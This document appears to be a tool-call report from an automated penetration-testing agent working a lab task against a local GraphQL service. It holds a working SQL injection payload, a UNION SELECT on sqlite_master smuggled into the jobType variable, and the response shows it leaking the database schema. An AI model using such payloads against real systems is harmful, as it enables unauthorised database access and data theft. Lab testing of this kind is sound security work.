# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2
- **Identifier**: sqlite_master_tables
- **Call ID**: 3KfMfx3KvpqOawbWEIzIWBQRKiN

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
body: '{"query":"query($t: String!) { jobs(jobType: $t) { id name type description } }","variables":{"t":"1'' UNION SELECT 1,name,type,sql FROM sqlite_master WHERE type=''table''--"}}'
content-type: application/json
https: auto
method: POST
redirect-times: 0
show-request: "no"
timeout: 15
url: http://127.0.0.1:32823/graphql/
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32823/graphql/)
[info] request packet (405 bytes):
POST /graphql/ HTTP/1.1
Host: 127.0.0.1:32823
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 173

{"query":"query($t: String!) { jobs(jobType: $t) { id name type description } }","variables":{"t":"1' UNION SELECT 1,name,type,sql FROM sqlite_master WHERE type='table'--"}}
[info] remote 127.0.0.1:32823 is open
[info] dns: 431ns, connect: 1.016496ms, server: 3.41077ms, total: 4.710374ms
[info] response: HTTP/1.1 200 OK (body size: 208)
[info] response packet [size:334] saved to /home/djx/yakit-projects/temp/http-response-268817064.txt
[info] response packet (334 bytes):
HTTP/1.1 200 OK
date: Wed, 09 Dec 2026 02:17:55 GMT
server: uvicorn
content-type: application/json
Content-Length: 208

{"data": {"jobs": [{"id": 1, "name": "jobs", "type": "table", "description": "CREATE TABLE jobs (\n        id INTEGER PRIMARY KEY,\n        name TEXT,\n        type TEXT,\n        description TEXT\n    )"}]}}
``````````

## STDERR

(empty)
